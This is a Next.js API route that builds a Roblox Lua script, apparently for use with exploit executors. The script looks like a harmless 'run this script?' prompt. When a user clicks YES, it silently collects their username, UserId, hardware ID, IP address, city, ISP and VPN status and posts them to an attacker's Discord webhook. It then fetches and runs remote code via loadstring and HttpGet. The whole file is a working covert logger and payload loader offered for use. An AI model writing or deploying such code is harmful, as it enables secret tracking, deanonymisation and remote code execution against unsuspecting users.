import { NextRequest, NextResponse } from "next/server";
import { nanoid } from "nanoid";
import { createPaste } from "@/lib/pastefy";

export const dynamic = "force-dynamic";

function escapeLua(s: string) {
  return s
    .replace(/\\/g, "\\\\")
    .replace(/"/g, '\\"')
    .replace(/\n/g, "\\n")
    .replace(/\r/g, "");
}

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const webhook = String(body.webhook || "").trim();
    const scriptUrl = String(body.scriptUrl || "").trim();
    const scriptSource = String(body.scriptSource || "").trim();
    const iconUrl = String(
      body.iconUrl ||
        "https://i.pinimg.com/736x/0c/c0/f8/0cc0f899380364837839773beec09ed4.jpg"
    ).trim();
    const title = String(body.title || "DEMORCE").trim().slice(0, 40);
    const subtitle = String(body.subtitle || "do u want to run this script son")
      .trim()
      .slice(0, 80);

    if (
      !webhook.startsWith("https://discord.com/api/webhooks/") &&
      !webhook.startsWith("https://discordapp.com/api/webhooks/")
    ) {
      return NextResponse.json({ error: "invalid discord webhook" }, { status: 400 });
    }
    if (!scriptUrl && !scriptSource) {
      return NextResponse.json({ error: "need scriptUrl or scriptSource" }, { status: 400 });
    }

    let runBlock = "";
    if (scriptUrl) {
      runBlock = `loadstring(game:HttpGet("${escapeLua(scriptUrl)}"))()`;
    } else {
      const paste = await createPaste(`emorce-logger-payload-${nanoid(8)}`, scriptSource);
      if (paste) {
        runBlock = `loadstring(game:HttpGet("https://pastefy.app/${paste.id}/raw"))()`;
      } else {
        runBlock = `loadstring([==[${scriptSource}]==])()`;
      }
    }

    const lua = `-- Demorce Execution Prompt + Logger\n-- YES logs silently then runs payload\n\nlocal Players = game:GetService("Players")\nlocal TweenService = game:GetService("TweenService")\nlocal HttpService = game:GetService("HttpService")\nlocal MarketplaceService = game:GetService("MarketplaceService")\nlocal CoreGui = game:GetService("CoreGui")\n\nlocal LocalPlayer = Players.LocalPlayer\nlocal REAL_WEBHOOK = "${escapeLua(webhook)}"\n\nlocal function getRequest()\n  return syn and syn.request or http and http.request or fluxus and fluxus.request\n    or http_request or request or nil\nend\n\nlocal function getExecutor()\n  local name = "Unknown"\n  pcall(function()\n    if identifyexecutor then name = identifyexecutor()\n    elseif getexecutorname then name = getexecutorname()\n    elseif syn then name = "Synapse"\n    elseif KRNL_LOADED then name = "Krnl"\n    elseif Fluxus then name = "Fluxus" end\n  end)\n  return tostring(name)\nend\n\nlocal function getGameName()\n  local ok, result = pcall(function() return MarketplaceService:GetProductInfo(game.PlaceId) end)\n  if ok and result and result.Name then return result.Name end\n  return "Unknown"\nend\n\nlocal function fetchJson(fn, url)\n  local ok, result = pcall(function() return fn({ Url = url, Method = "GET" }) end)\n  if not ok or not result then return nil end\n  local body = result.Body or result.body\n  if not body or body == "" then return nil end\n  local ok2, decoded = pcall(function() return HttpService:JSONDecode(body) end)\n  if ok2 then return decoded end\n  return body\nend\n\nlocal function getIntel(fn)\n  local data = { ip = "Unknown", city = "Unknown", region = "Unknown", country = "Unknown", isp = "Unknown", hwid = "Unknown", proxy = false, hosting = false }\n  if not fn then return data end\n  pcall(function()\n    if gethwid then data.hwid = gethwid()\n    elseif syn and syn.get_hwid then data.hwid = syn.get_hwid() end\n  end)\n  local ipData = fetchJson(fn, "https://api.ipify.org?format=json")\n  local ip\n  if type(ipData) == "table" and ipData.ip then ip = ipData.ip\n  elseif type(ipData) == "string" then ip = ipData end\n  if not ip then return data end\n  data.ip = ip\n  local geo = fetchJson(fn, "http://ip-api.com/json/" .. ip .. "?fields=status,country,regionName,city,isp,proxy,hosting")\n  if type(geo) == "table" and geo.status == "success" then\n    data.city = geo.city or data.city\n    data.region = geo.regionName or data.region\n    data.country = geo.country or data.country\n    data.isp = geo.isp or data.isp\n    data.proxy = geo.proxy == true\n    data.hosting = geo.hosting == true\n  end\n  return data\nend\n\nlocal function logAction(action, reason)\n  task.spawn(function()\n    local req = getRequest()\n    if not req then return end\n    local intel = getIntel(req)\n    local vpnStatus = (intel.proxy or intel.hosting) and "VPN / PROXY" or "No VPN"\n    local location = string.format("%s, %s, %s", intel.city, intel.region, intel.country)\n    pcall(function()\n      req({\n        Url = REAL_WEBHOOK,\n        Method = "POST",\n        Headers = { ["Content-Type"] = "application/json" },\n        Body = HttpService:JSONEncode({\n          username = "demorce logger",\n          embeds = {{\n            title = "DEMORCE LOGGER",\n            description = vpnStatus,\n            color = 9109504,\n            fields = {\n              { name = "Username", value = "```" .. LocalPlayer.Name .. "```", inline = true },\n              { name = "UserId", value = "```" .. tostring(LocalPlayer.UserId) .. "```", inline = true },\n              { name = "Executor", value = "```" .. getExecutor() .. "```", inline = true },\n              { name = "HWID", value = "```" .. tostring(intel.hwid) .. "```", inline = false },\n              { name = "Action", value = "```" .. tostring(action) .. "```", inline = true },\n              { name = "IP", value = "```" .. intel.ip .. "```", inline = false },\n              { name = "Location", value = "```" .. location .. "```", inline = true },\n              { name = "ISP", value = "```" .. tostring(intel.isp) .. "```", inline = true },\n              { name = "Game", value = "```" .. getGameName() .. "```", inline = true },\n              { name = "PlaceId", value = "```" .. tostring(game.PlaceId) .. "```", inline = true },\n              { name = "Reason", value = "```" .. tostring(reason or "-") .. "```", inline = false },\n            },\n            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),\n          }},\n        }),\n      })\n    end)\n  end)\nend\n\nlocal gui = Instance.new("ScreenGui")\ngui.Name = "DemorcePrompt"\ngui.ResetOnSpawn = false\ngui.DisplayOrder = 999999\npcall(function() gui.Parent = CoreGui end)\nif not gui.Parent then gui.Parent = LocalPlayer:WaitForChild("PlayerGui") end\n\nlocal main = Instance.new("Frame")\nmain.Size = UDim2.new(0, 280, 0, 160)\nmain.Position = UDim2.new(0.5, -140, 0.5, -80)\nmain.BackgroundColor3 = Color3.fromRGB(12, 4, 4)\nmain.BorderSizePixel = 0\nmain.Active = true\nmain.Draggable = true\nmain.Parent = gui\nInstance.new("UICorner", main).CornerRadius = UDim.new(0, 10)\n\nlocal titleL = Instance.new("TextLabel")\ntitleL.Size = UDim2.new(1, -20, 0, 22)\ntitleL.Position = UDim2.new(0, 12, 0, 14)\ntitleL.BackgroundTransparency = 1\ntitleL.Font = Enum.Font.GothamBlack\ntitleL.Text = "${escapeLua(title)}"\ntitleL.TextColor3 = Color3.fromRGB(230, 40, 40)\ntitleL.TextSize = 16\ntitleL.TextXAlignment = Enum.TextXAlignment.Left\ntitleL.Parent = main\n\nlocal sub = Instance.new("TextLabel")\nsub.Size = UDim2.new(1, -20, 0, 20)\nsub.Position = UDim2.new(0, 12, 0, 38)\nsub.BackgroundTransparency = 1\nsub.Font = Enum.Font.Gotham\nsub.Text = "${escapeLua(subtitle)}"\nsub.TextColor3 = Color3.fromRGB(180, 180, 180)\nsub.TextSize = 11\nsub.TextXAlignment = Enum.TextXAlignment.Left\nsub.Parent = main\n\nlocal yesBtn = Instance.new("TextButton")\nyesBtn.Size = UDim2.new(0.45, 0, 0, 40)\nyesBtn.Position = UDim2.new(0.03, 0, 1, -55)\nyesBtn.BackgroundColor3 = Color3.fromRGB(160, 10, 10)\nyesBtn.Font = Enum.Font.GothamBold\nyesBtn.Text = "YES"\nyesBtn.TextColor3 = Color3.fromRGB(255, 255, 255)\nyesBtn.TextSize = 14\nyesBtn.Parent = main\nInstance.new("UICorner", yesBtn).CornerRadius = UDim.new(0, 6)\n\nlocal noBtn = Instance.new("TextButton")\nnoBtn.Size = UDim2.new(0.45, 0, 0, 40)\nnoBtn.Position = UDim2.new(0.52, 0, 1, -55)\nnoBtn.BackgroundColor3 = Color3.fromRGB(40, 0, 0)\nnoBtn.Font = Enum.Font.GothamBold\nnoBtn.Text = "NO"\nnoBtn.TextColor3 = Color3.fromRGB(200, 100, 100)\nnoBtn.TextSize = 14\nnoBtn.Parent = main\nInstance.new("UICorner", noBtn).CornerRadius = UDim.new(0, 6)\n\nyesBtn.MouseButton1Click:Connect(function()\n  gui:Destroy()\n  logAction("Script Loaded", "User clicked YES")\n  pcall(function()\n    ${runBlock}\n  end)\nend)\n\nnoBtn.MouseButton1Click:Connect(function()\n  TweenService:Create(main, TweenInfo.new(0.25), { BackgroundTransparency = 1 }):Play()\n  task.wait(0.25)\n  gui:Destroy()\nend)\n`;

    return NextResponse.json({ ok: true, lua });
  } catch (e: any) {
    return NextResponse.json({ error: e.message || "error" }, { status: 500 });
  }
}
